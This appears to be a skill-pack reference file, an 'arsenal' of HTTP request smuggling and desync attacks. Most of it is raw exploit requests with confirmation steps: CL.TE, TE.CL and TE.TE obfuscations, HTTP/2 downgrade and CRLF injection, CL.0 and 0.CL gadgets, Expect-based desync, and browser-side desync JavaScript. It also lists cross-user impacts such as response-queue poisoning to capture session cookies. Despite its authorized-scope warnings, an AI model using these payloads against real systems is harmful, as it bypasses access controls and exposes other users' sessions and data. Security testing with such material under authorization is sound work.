# HTTP Desync / Request Smuggling Arsenal — `godmode-request-smuggling`

Every detection probe and exploit body, per class, with the exact bytes and the response that confirms each. **Authorized scope only — desync is cross-user by nature; use the self-targeted PoCs and never leave a persistent primitive running on shared infra.** All bodies use `\r\n` line endings. In Burp Repeater disable "Update Content-Length", enable "Send over single connection", and for HTTP/2 use Inspector/raw mode. `SKILL.md` carries the curated subset + methodology.

Legend: `[CRLF]`=`\r\n`, `§`=marker you watch for in the *second* response.

---

## 0. Pre-flight — is there anything to desync?

```bash
curl -sI https://target.example/ | grep -iE 'via|x-cache|cf-ray|x-served-by|age|server|x-amz-cf|x-akamai'
curl -sI --http2 https://target.example/ -o /dev/null -w 'ver=%{http_version}\n'   # HTTP/2 edge?
```
No two-tier chain, or HTTP/2 end-to-end upstream → class is mostly dead. A downgrade (`h2` client, `http/1.1` upstream) re-opens everything.

---

## 1. CL.TE (front-end Content-Length, back-end Transfer-Encoding)

Detection (hang = positive, repeat 3×):
```http
POST / HTTP/1.1
Host: target.example
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```
Exploit (prefix next request with `GET /admin`):
```http
POST / HTTP/1.1
Host: target.example
Content-Length: 35
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X: X
```

## 2. TE.CL (front-end TE, back-end CL)

Prefer HTTP Request Smuggler's differential probe (manual timing can wedge the socket).
```http
POST / HTTP/1.1
Host: target.example
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Host: target.example
Content-Length: 15

x=1
0

```
> Chunk size `5c` is hex and must equal the smuggled block length. Back-end (CL=4) reads only `5c[CRLF]`, queuing `GPOST...`.

## 3. TE.TE (both speak TE — obfuscate so one tier ignores it)

```text
Transfer-Encoding: chunked
Transfer-Encoding: x
---
Transfer-Encoding:[space]chunked
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked        (leading space / folded)
Transfer-Encoding
[space]: chunked                          (header-name split across lines)
Transfer-Encoding: chunked[CR]            (bare CR before LF)
Transfer-Encoding: chunked\x0b            (vertical tab / form feed)
Transfer-Encoding: "chunked"              (quoted value)
Transfer-Encoding: cHuNkEd                (case)
X: X[LF]Transfer-Encoding: chunked        (embedded newline smuggles the header)
Transfer-Encoding: chunk                  (partial / prefix)
Transfer-Encoding:chunked                 (no space)
```
> One obfuscation that one tier accepts and the other rejects collapses TE.TE → CL.TE or TE.CL.

## 4. HTTP/2 downgrade — H2.TE

Send as real HTTP/2; the edge ignores the body-framing header, the downgraded back-end honours it.
```
:method POST  :path /  :authority target.example
transfer-encoding: chunked

0

GET /admin HTTP/1.1
X: X
```

## 5. HTTP/2 downgrade — H2.CL

```
:method POST  :path /  :authority target.example
content-length: 0

GET /admin HTTP/1.1
X: X
```

## 6. HTTP/2 CRLF / header injection (downgrade stacks that don't strip CRLF)

```
# CRLF inside a header VALUE injects a whole header / framing on downgrade
foo: bar[CRLF]Transfer-Encoding: chunked
# CRLF inside a header NAME (some stacks)
foo[CRLF]Transfer-Encoding: chunked: x
# inject a full request line via the :path or a header value
:path  /x HTTP/1.1[CRLF]Host: target.example[CRLF]...
```

## 7. CL.0 (back-end ignores the body on this route; front-end forwards it)

Target body-ignoring routes: static files, redirects, `OPTIONS`, some 404/405 handlers.
```http
POST /static/style.css HTTP/1.1
Host: target.example
Content-Length: 34
Connection: keep-alive

GET /admin HTTP/1.1
Foo: bar
```
> Second request on the socket gets the smuggled `GET /admin`.

## 8. 0.CL + early-response gadget (2025 desync endgame)

0.CL = front-end treats body as length 0, back-end reads the CL. Historically "unexploitable" until an **early-response gadget** (route that answers before reading the body) desyncs the socket.
```text
Gadgets that respond early:
  - large static asset (response starts before body consumed)
  - 301/302 redirect routes
  - 400/404/405 error handlers
  - reserved Windows/IIS device names: /con /nul /aux /prn /com1 /lpt1 (instant response)
Method: send the 0.CL probe against the gadget route; a premature response = socket desynced
        -> then confirm by converting to CL.0 (smuggle a line and read it back on req 2).
```

## 9. Expect-based desync (CVE-2025-32094 class)

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 39
Expect: 100-continue

GET /admin HTTP/1.1
Host: target.example

```
Obfuscated / folded variants to try (the Akamai case hinged on a rewritten-but-unhonoured folded Expect):
```text
Expect:[tab]100-continue
Expect: y 100-continue
Expect: 100-continue, 100-continue        (duplicate)
[space]Expect: 100-continue               (leading space / fold)
# pair with an OPTIONS-with-body request, which some tiers mis-forward
```

## 10. Client-side (browser-powered) desync

CL.0 on a cross-origin-reachable endpoint, triggered from the victim's own browser — no MITM.
```js
// attacker page; abuses the victim's connection pool
fetch('https://target.example/vuln-endpoint', {
  method: 'POST',
  body: 'GET /some-reflecting-path HTTP/1.1\r\nFoo: bar',
  mode: 'no-cors', credentials: 'include',
}).then(() => location = 'https://target.example/');
```
Report-grade PoC: reflect a benign marker you control (`§`) back to your own next request; do not steal real users' data.

## 11. Impact primitives (choose per scope)

```text
front-end auth bypass : smuggle GET /admin so back-end serves a front-end-blocked route
response-queue poison : desync responses by one -> next user gets your response, you get theirs
                        (captures their Cookie/CSRF) — CROSS-USER; only with approval + a window
request tunnelling    : smuggle a request whose body reflects captured headers (search field)
cache poisoning       : persist the injected response via godmode-web-cache-poisoning
```

## 12. Confirmation rule

```text
Timing to FIND it. Differential (self-targeted 404/405/§) to PROVE it. Never a live-user payload to "confirm".
HTTP Request Smuggler "confirmation" mode sends smuggle+normal on one socket and watches req 2 change.
```

## 13. Tooling

```bash
# Burp HTTP Request Smuggler (v3): Smuggle probe -> runs CL.TE/TE.CL/H2/0.CL/CL.0/Expect permutations
# Turbo Intruder: scripted single-connection send for custom bodies
# smuggler.py: python CL/TE permutation scanner
# h2csmuggler: HTTP/2 cleartext upgrade smuggling
# http1mustdie.com: 2025 desync endgame scanner (0.CL/Expect/early-response)
```
